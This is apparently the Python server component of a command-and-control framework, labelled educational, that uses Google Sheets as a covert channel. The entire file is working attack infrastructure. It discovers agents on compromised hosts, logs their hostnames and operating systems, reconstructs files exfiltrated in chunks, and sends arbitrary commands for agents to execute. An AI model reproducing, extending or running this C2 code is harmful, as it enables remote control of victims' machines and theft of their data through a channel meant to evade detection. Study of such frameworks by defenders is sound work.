#!/usr/bin/env python3
"""
C2 Server - "Le Chef"
Developed by Maria

This monitors the master sheet for agents and manages communication.
"""
import time
from pathlib import Path
import sys

# Add parent directory to path for imports
_parent_dir = str(Path(__file__).parent.parent)
if _parent_dir not in sys.path:
    sys.path.insert(0, _parent_dir)

from common.config import (
    MASTER_SHEET_ID,
    C2_CREDENTIALS,
    MASTER_POLL_INTERVAL,
    AGENT_MONITOR_INTERVAL
)
from common.utils import get_timestamp, generate_task_id
from common.sheet_manager import MasterSheetManager
from common.master_setup import auto_setup_master

# Import server modules
try:
    from server.agent_session import AgentSession
    from server.file_reconstructor import FileReconstructor
except (ImportError, ModuleNotFoundError):
    # Running directly from server/ directory
    from agent_session import AgentSession
    from file_reconstructor import FileReconstructor


class C2Server:
    """Main C2 server controller"""

    def __init__(self):
        # Auto-setup master sheet if needed
        self.master_sheet_id = self._ensure_master_sheet()

        self.master_manager = MasterSheetManager(C2_CREDENTIALS, self.master_sheet_id)
        self.file_reconstructor = FileReconstructor()
        self.active_agents = {}  # agent_id -> AgentSession
        self.running = False

    def _ensure_master_sheet(self):
        """Ensure master sheet exists, create if needed"""
        global MASTER_SHEET_ID

        if MASTER_SHEET_ID is None:
            print("[*] No master sheet configured - auto-creating...")
            MASTER_SHEET_ID = auto_setup_master()
            return MASTER_SHEET_ID

        # Verify existing sheet is accessible
        try:
            test_manager = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID)
            test_manager.get_all_agents()
            print(f"[+] Using existing master sheet: {MASTER_SHEET_ID}")
            return MASTER_SHEET_ID
        except Exception as e:
            print(f"[!] Existing master sheet not accessible: {e}")
            print(f"[*] Creating new master sheet...")
            MASTER_SHEET_ID = auto_setup_master()
            return MASTER_SHEET_ID

    def discover_agents(self):
        """Poll master sheet for registered agents"""
        try:
            agents = self.master_manager.get_all_agents()

            for agent_record in agents:
                agent_id = agent_record.get('Agent_ID')

                if not agent_id:
                    continue

                # Check if this is a new agent
                if agent_id not in self.active_agents:
                    print(f"\n[!] NEW AGENT DISCOVERED")
                    print(f"    Agent ID: {agent_id}")
                    print(f"    Sheet ID: {agent_record.get('Sheet_ID')}")
                    print(f"    Hostname: {agent_record.get('Hostname')}")
                    print(f"    OS: {agent_record.get('OS')}")
                    print(f"    First Seen: {agent_record.get('First_Seen')}")

                    # Create session
                    session = AgentSession(
                        agent_id=agent_id,
                        sheet_id=agent_record.get('Sheet_ID'),
                        hostname=agent_record.get('Hostname'),
                        os_info=agent_record.get('OS'),
                        first_seen=agent_record.get('First_Seen')
                    )

                    self.active_agents[agent_id] = session

                else:
                    # Update existing agent
                    session = self.active_agents[agent_id]
                    last_beacon = agent_record.get('Last_Beacon', session.last_seen)
                    session.update_last_seen(last_beacon)
                    session.status = agent_record.get('Status', 'active')

        except Exception as e:
            print(f"[!] Error discovering agents: {e}")

    def monitor_agent(self, agent_id: str):
        """Monitor a specific agent for new data"""
        session = self.active_agents.get(agent_id)
        if not session:
            return

        try:
            # Get exfiltration data
            exfil_data = session.get_exfil_data()

            if exfil_data:
                # Group by session
                grouped = self.file_reconstructor.group_by_session(exfil_data)

                for session_id, chunks in grouped.items():
                    # Check if we've already processed this session
                    if session_id in session.exfil_sessions:
                        continue

                    # Analyze session
                    analysis = self.file_reconstructor.analyze_session(session_id, chunks)

                    if analysis['complete']:
                        print(f"\n[+] Complete session detected: {session_id}")
                        print(f"    Agent: {session.hostname} ({agent_id[:8]})")

                        # Reconstruct file
                        try:
                            output_path = self.file_reconstructor.reconstruct_session(
                                session_id,
                                chunks,
                                agent_id
                            )

                            # Mark as processed
                            session.exfil_sessions[session_id] = {
                                'output_path': output_path,
                                'timestamp': get_timestamp()
                            }

                        except Exception as e:
                            print(f"[!] Reconstruction failed: {e}")

        except Exception as e:
            print(f"[!] Error monitoring agent {agent_id[:8]}: {e}")

    def monitor_all_agents(self):
        """Monitor all active agents"""
        for agent_id in list(self.active_agents.keys()):
            self.monitor_agent(agent_id)

    def task_agent(self, agent_id: str, command: str, args: str = ''):
        """Send task to an agent"""
        session = self.active_agents.get(agent_id)
        if not session:
            print(f"[!] Agent not found: {agent_id}")
            return None

        task_id = generate_task_id()
        timestamp = get_timestamp()

        try:
            session.create_task(task_id, command, args, timestamp)
            print(f"[+] Task created: {task_id}")
            print(f"    Agent: {session.hostname} ({agent_id[:8]})")
            print(f"    Command: {command} {args}")
            return task_id

        except Exception as e:
            print(f"[!] Failed to create task: {e}")
            return None

    def list_agents(self):
        """Display list of active agents"""
        if not self.active_agents:
            print("\n[·] No agents registered")
            return

        print(f"\n{'=' * 80}")
        print(f"ACTIVE AGENTS ({len(self.active_agents)})")
        print(f"{'=' * 80}")

        for agent_id, session in self.active_agents.items():
            print(f"\n[{agent_id[:8]}] {session.hostname}")
            print(f"  OS: {session.os_info}")
            print(f"  Status: {session.status}")
            print(f"  First Seen: {session.first_seen}")
            print(f"  Last Seen: {session.last_seen}")
            print(f"  Sheet ID: {session.sheet_id}")
            print(f"  Sessions: {len(session.exfil_sessions)}")

    def run_daemon(self):
        """Run C2 server as daemon"""
        print("=" * 80)
        print("    AptSheet C2 Server - Educational Framework")
        print("=" * 80)
        print(f"\n[*] Master Sheet ID: {self.master_sheet_id}")
        print(f"[*] Master poll interval: {MASTER_POLL_INTERVAL}s")
        print(f"[*] Agent monitor interval: {AGENT_MONITOR_INTERVAL}s")
        print("\n[*] Monitoring for agents...\n")

        self.running = True
        last_master_poll = 0
        iteration = 0

        try:
            while self.running:
                iteration += 1
                current_time = time.time()

                # Poll master sheet periodically
                if current_time - last_master_poll >= MASTER_POLL_INTERVAL:
                    self.discover_agents()
                    last_master_poll = current_time

                # Monitor all agents
                if self.active_agents:
                    self.monitor_all_agents()
                else:
                    if iteration % 10 == 0:
                        print(f"[·] Waiting for agents... (iteration {iteration})")

                time.sleep(AGENT_MONITOR_INTERVAL)

        except KeyboardInterrupt:
            print("\n\n[*] C2 Server interrupted by user")
            self.running = False


def main():
    """Main entry point"""
    server = C2Server()
    server.run_daemon()


if __name__ == '__main__':
    main()
